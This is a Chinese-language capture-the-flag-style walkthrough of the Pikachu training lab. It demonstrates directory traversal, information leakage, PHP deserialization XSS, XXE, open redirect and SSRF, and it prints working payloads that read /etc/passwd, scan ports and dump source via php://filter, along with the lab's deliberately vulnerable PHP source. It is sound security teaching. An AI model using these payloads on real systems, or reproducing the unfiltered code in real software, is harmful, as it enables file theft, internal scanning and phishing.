在web功能设计中，很多时候我们会要将需要访问的文件定义成变量，从而让前端的功能便的更加灵活

当用户发起一个前端的请求时，便会将请求的这个文件的值（比如文件名称）传递到后台，后台再执行其对应的文件。在这个过程中，如果后台没有对前端传进来的值进行严格的安全考虑，则攻击者可能会通过`../`这样的手段让后台打开或者执行一些其他的文件，从而导致后台服务器上其他目录的文件结果被遍历出来，形成目录遍历漏洞
看到这里，你可能会觉得目录遍历漏洞和不安全的文件下载甚至文件包含漏洞差不多，是的，目录遍历漏洞形成的最主要的原因跟这两者一样，这些漏洞都是在功能设计中将要操作的文件使用变量的方式传递给了后台而又没有进行严格的安全考虑而造成的，只是出现的位置所展现的现象不一样，因此，这里还是单独拿出来定义一下

需要区分一下的是，如果你通过不带参数的url（比如：http://xxxx/doc）列出了doc文件夹里面所有的文件，这种情况我们称为[敏感信息泄露](/posts/2022-08-28-pikachu/#敏感信息泄露)而并不归为目录遍历漏洞

### 目录遍历

页面给出两个超链接，点击一下会弹出文本

![img](./images/151.png)

看看URL，发现是通过GET请求传入文件路径进行读取

```
http://light.asuka39.top:9000/vul/dir/dir_list.php?title=jarheads.php
```

我们输入足够的`../`跳转到根目录，然后读取服务器操作系统的重要文件，比如`/etc/passwd`

```
http://light.asuka39.top:9000/vul/dir/dir_list.php?title=../../../../../../../etc/passwd
```

![img](./images/152.webp)

## 敏感信息泄露

### 概述

由于后台人员的疏忽或者不当的设计，导致不应该被前端用户看到的数据被轻易的访问到，比如：

- 通过访问url下的目录，可以直接列出目录下的文件列表
- 输入错误的url参数后报错信息里面包含操作系统、中间件、开发语言的版本或其他信息
- 前端的源码（html、css、js）里面包含了敏感信息，比如后台登录地址、内网接口信息、甚至账号密码等

类似以上这些情况，我们称为敏感信息泄露

敏感信息泄露虽然一直被评为危害比较低的漏洞，但这些敏感信息往往给攻击着实施进一步的攻击提供很大的帮助，甚至会直接造成严重的损失

因此，在web应用的开发上，除了要进行安全的代码编写，也需要注意对敏感信息的合理处理

### IcanseeyourABC

这个漏洞不必做过多解说

右键查看前端源码，留有后台开发时方便测试用的注释

![img](./images/153.webp)

登录后查看cookie，发现账号和密码的哈希值都被直接写进了cookie里

![img](./images/154.webp)

通过URL可以直接查看目录信息、操作系统版本、Web服务器应用版本、IP地址和端口号

![img](./images/155.png)

这些疏忽都或多或少暴露出很多信息，若有黑客攻击，这些信息无疑会成为他们的最大助力

## PHP反序列化

### 概述

在理解这个漏洞前，你需要先搞清楚php中`serialize()`、`unserialize()`这两个函数

#### 序列化`serialize()`

序列化说通俗点就是把一个对象变成可以传输的字符串，比如下面是一个对象

```php
class S{
    public $test="pikachu";
}
$s=new S(); //创建一个对象
serialize($s); //把这个对象进行序列化
```

序列化后得到的结果是这个样子的：

```
O:1:"S":1:{s:4:"test";s:7:"pikachu";}
```

- `O`：代表object
- `1`：代表对象名字长度为一个字符
- `S`：对象的名称
- `1`：代表对象里面有一个变量
- `s`：数据类型
- `4`：变量名称的长度
- `test`：变量名称
- `s`：数据类型
- `7`：变量值的长度
- `pikachu`：变量值

#### 反序列化`unserialize()`

反序列化就是把被序列化的字符串还原为对象，然后在接下来的代码中继续使用

```php
$u=unserialize("O:1:"S":1:{s:4:"test";s:7:"pikachu";}");
echo $u->test; //得到的结果为pikachu
```

序列化和反序列化本身没有问题，但是如果反序列化的内容是用户可以控制的，且后台不正当的使用了PHP中的魔法函数，就会导致安全问题

常见的几个魔法函数：

- `__construct()`：当一个对象创建时被调用
- `__destruct()`：当一个对象销毁时被调用
- `__toString()`：当一个对象被当作一个字符串使用
- `__sleep()`：在对象在被序列化之前运行
- `__wakeup()`：将在序列化之后立即被调用

漏洞举例：

```php
class S{
    var $test = "pikachu";
    function __destruct(){
       echo $this->test;
     }
}
$s = $_GET['test'];
@$unser = unserialize($a);
```

payload：

```php
O:1:"S":1:{s:4:"test";s:29:"<script>alert('xss')</script>";}
```

### PHP反序列化漏洞

页面给了一个可以接受序列化数据的api

![img](./images/156.webp)

这还不够劲爆吗

我们先来手搓一个类然后打印出序列化后的字符串

```php
<?php

class s{
    var $test = "<script>alert('xss')</script>";
}

echo '<br>';
$a = new s();
echo serialize($a);

?>
```

浏览器打开，查看源代码得到序列化好的payload

```php
O:1:"s":1:{s:4:"test";s:29:"<script>alert('xss')</script>";}
```

![img](./images/157.webp)

看看后端源码片段

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "unser.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

class S{
    var $test = "pikachu";
    function __construct(){
        echo $this->test;
    }
}

//O:1:"S":1:{s:4:"test";s:29:"<script>alert('xss')</script>";}
$html='';
if(isset($_POST['o'])){
    $s = $_POST['o'];
    if(!@$unser = unserialize($s)){
        $html.="<p>大兄弟,来点劲爆点儿的!</p>";
    }else{
        $html.="<p>{$unser->test}</p>";
    }

}

?>
```

源码使用了`__construct()`函数，函数会在类被创建时立即被调用

可以看到程序并没有对传入的类进行校验，而直接输出到前端，这就造成了漏洞

这类反序列化漏洞要根据攻击对象的实际操作来加以利用，比如输出到前端就可以利用XSS、输送到数据库就可以利用SQL注入等等

## XXE

### 概述

XXE（xml external entity injection）即“xml外部实体注入漏洞”，简单概括一下就是“攻击者通过向服务器注入指定的xml实体内容，从而让服务器按照指定的配置进行执行导致问题”。也就是说服务端接收和解析了来自用户端的xml数据，而又没有做严格的安全控制，最终导致xml外部实体注入

现在很多语言里面对应的解析xml的函数默认是禁止解析外部实体内容的，也就直接避免了这个漏洞

以PHP为例，在PHP里面解析xml使用的是[Libxml](https://www.runoob.com/php/php-ref-libxml.html)，而其在≥2.9.0的版本中默认禁止解析xml外部实体内容

XML简介：

- XML指可扩展标记语言（eXtensible Markup Language）
- XML被设计用来传输和存储数据，不用于表现和展示数据，而HTML 则用来表现数据

XML文档格式：

```xml
<!--第一部分：XML声明-->
<?xml version="1.0"?>

<!--第二部分：文档类型定义DTD-->
<!DOCTYPE note [  <!--定义此文档是note类型的文档-->
    <!ENTITY entity-name SYSTEM "URL/URL">  <!--外部实体声明-->
]>

<!--第三部分：文档元素-->
<note>
<to>Dave</to>
<from>Tom</from>
<head>Reminder</head>
<body>You are a good man</body>
</note>
```

文档类型定义（Document Type Definition，DTD），是用来为XML文档定义语法约束的

- DTD内部声明：`<!DOCTYPE 根元素[元素声明]>`
- DTD外部引用：`<!DOCTYPE 根元素名称SYSTEM "外部的DTD的URI">`
- 引用公共的DTD：`<!DOCTYPE 根元素名称 PUBLIC "DTD标识名" "公共DTD的URI">`

外部实体引用payload：

```xml
<?xml version="1.0"?>
<!DOCTYPE ANY [
    <!ENTITY f SYSTEM "file:///etc/passwd">  //将file的内容赋值给f
]>
<x>&f;</x>  //读取f可读取的file的值
```

外部引用还可以支持http、file、ftp等协议

`simplexml_load_string()`：

用于接收格式正确的XML文档，并解析成`SimpleXMLElement`对象

更多关于XML的知识可以参看[菜鸟教程](https://www.runoob.com/xml/xml-tutorial.html)

### XXE漏洞

页面给出一个接收XML数据的api

先输入正常的XML试试

```xml
<?xml version="1.0"?>
<!DOCTYPE note [<!ENTITY a "XML">]>
<x>&a;</x>
```

![img](./images/158.webp)

构造payload

```xml
<?xml version="1.0"?>
<!DOCTYPE ANY [<!ENTITY f SYSTEM "file:///etc/passwd">]>
<x>&f;</x>
```

![img](./images/159.png)

这样敏感数据就被打印出来了

## URL重定向

### 概述

不安全的url跳转问题可能发生在一切执行了URL地址跳转的地方
如果后端采用了前端传进来的（可能是用户传参，或者之前预埋在前端页面的url地址）参数作为了跳转的目的地，而又没有做判断的话就可能发生“跳错对象”的问题

url跳转比较直接的危害是钓鱼，即攻击者使用漏洞方的域名（比如一个比较出名的公司域名往往会让用户放心的点击）做掩盖，而最终跳转的确实钓鱼网站

### 不安全的URL跳转

页面有四个a标签，点击第四个弹出一行字

![img](./images/160.png)

看看地址栏URL

```
http://light.asuka39.top:9000/vul/urlredirect/urlredirect.php?url=i
```

这样的URL传参其实可以将参数改成恶意站点，比如

```
http://light.asuka39.top:9000/vul/urlredirect/urlredirect.php?url=http://asuka39.top/
```

太罪恶辣

由于URL较长，不知情的用户往往只看到URL前面的片段就直接点击而被跳转到恶意站点

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "urlredirect.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

$html="";
if(isset($_GET['url']) && $_GET['url'] != null){
    $url = $_GET['url'];
    if($url == 'i'){
        $html.="<p>好的,希望你能坚持做你自己!</p>";
    }else {
        header("location:{$url}");
    }
}

?>
```

可以看到后端并没有对传参进行过滤，这样很容易被非法分子利用

总而言之，互联网弄潮儿们平时冲浪还是要擦亮眼睛小心谨慎，不要乱点链接

## SSRF

### 概述

服务器端请求伪造（Server-Side Request Forgery，SSRF）形成的原因大都是由于服务端提供了从其他服务器应用获取数据的功能，但又没有对目标地址做严格过滤与限制，导致攻击者可以传入任意的地址来让后端服务器对其发起请求，并返回对该目标地址请求的数据

数据流：攻击者–>服务器–>目标地址

根据后台使用的函数的不同,对应的影响和利用方法又有不一样

PHP中下面函数的使用不当会导致SSRF

- `file_get_contents()`
- `fsockopen()`
- `curl_exec()`

如果一定要通过后台服务器远程去对用户指定（或者预埋在前端的请求）的地址进行资源请求，则务必要做好目标地址的过滤

### SSRF（curl）

页面给出一个超链接，点开返回一段文字

![img](./images/161.png)

看看URL，发现是通过GET请求给服务器传入一个URL

```
http://light.asuka39.top:9000/vul/ssrf/ssrf_curl.php?url=http://127.0.0.1/vul/ssrf/ssrf_info/info1.php
```

改一下URL就可以将此服务器当做跳板从别的站点获取信息

```
http://light.asuka39.top:9000/vul/ssrf/ssrf_curl.php?url=http://www.baidu.com
```

![img](./images/162.webp)

还可以用来扫描其他服务器的端口

```
http://light.asuka39.top:9000/vul/ssrf/ssrf_curl.php?url=http://light.asuka39.top:9002
```

![img](./images/163.webp)

看看后端源码片段，使用了`curl_exec()`函数

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "ssrf_curl.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$FILEDIR = $_SERVER['PHP_SELF'];
$RD = explode('/',$FILEDIR)[1];

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

//payload:
//file:///etc/passwd  读取文件
//http://192.168.1.15:22 根据banner返回,错误提示,时间延迟扫描端口

if(isset($_GET['url']) && $_GET['url'] != null){

    //接收前端URL没问题,但是要做好过滤,如果不做过滤,就会导致SSRF
    $URL = $_GET['url'];
    $CH = curl_init($URL);
    curl_setopt($CH, CURLOPT_HEADER, FALSE);
    curl_setopt($CH, CURLOPT_SSL_VERIFYPEER, FALSE);
    $RES = curl_exec($CH);
    curl_close($CH) ;
//ssrf的问是:前端传进来的url被后台使用curl_exec()进行了请求,然后将请求的结果又返回给了前端。
//除了http/https外,curl还支持一些其他的协议curl --version 可以查看其支持的协议,telnet
//curl支持很多协议，有FTP, FTPS, HTTP, HTTPS, GOPHER, TELNET, DICT, FILE以及LDAP
    echo $RES;

}

?>
```

### SSRF（file_get_content）

同样是GET请求传入URL，服务器通过传入的URL获取信息

![img](./images/164.png)

```
http://light.asuka39.top:9000/vul/ssrf/ssrf_fgc.php?file=http://127.0.0.1/vul/ssrf/ssrf_info/info2.php
```

其实和之前的情况差不多，但是`file_get_contents()`函数支持PHP内置方法读取源码

构造payload，将源码文件通过Base64加密后传到前端

```
php://filter/read=convert.base64-encode/resource=ssrf.php
```

![img](./images/165.webp)

解密后就能拿到后端源码了

![img](./images/166.webp)

看看后端源码片段，使用了`file_get_contents()`函数

```php
<?php

$SELF_PAGE = substr($_SERVER['PHP_SELF'],strrpos($_SERVER['PHP_SELF'],'/')+1);

if ($SELF_PAGE = "ssrf_fgc.php"){
    $ACTIVE = array('','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','active open','','','active','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','','');
}

$FILEDIR = $_SERVER['PHP_SELF'];
$RD = explode('/',$FILEDIR)[1];

$PIKA_ROOT_DIR =  "../../";
include_once $PIKA_ROOT_DIR.'header.php';

//读取PHP文件的源码:php://filter/read=convert.base64-encode/resource=ssrf.php
//内网请求:http://x.x.x.x/xx.index
if(isset($_GET['file']) && $_GET['file'] !=null){
    $filename = $_GET['file'];
    $str = file_get_contents($filename);
    echo $str;
}

?>
```

不同的函数支持不同的网络协议，实际情况中我们可以利用不同的函数所支持的各种协议构造payload来达到目的

## 后记

pikachu靶场到此就通关了

不难看到这个靶场的难度还是非常低的，既可以作为像我这样的web小白的最佳入门，也非常适合作为平时少接触甚至不接触安全领域的大家的一次网络安全科普

接下来就要跨出新手村了，希望有一天能独当一面，挖掘出属于我自己的0Day漏洞

- *[B站 - pi](https://www.bilibili.com/video/BV1Bp4y1q7XF)*[*kachu靶场全通关讲解（含代码审计）*](https://www.bilibili.com/video/BV1Bp4y1q7XF)
- *[GitHub - zhuifengshaonianhanlu/pikachu](https://github.com/zhuifengshaonianhanlu/pikachu)*
- [*DockerHub - area39/pikachu*](https://hub.docker.com/r/area39/pikachu)
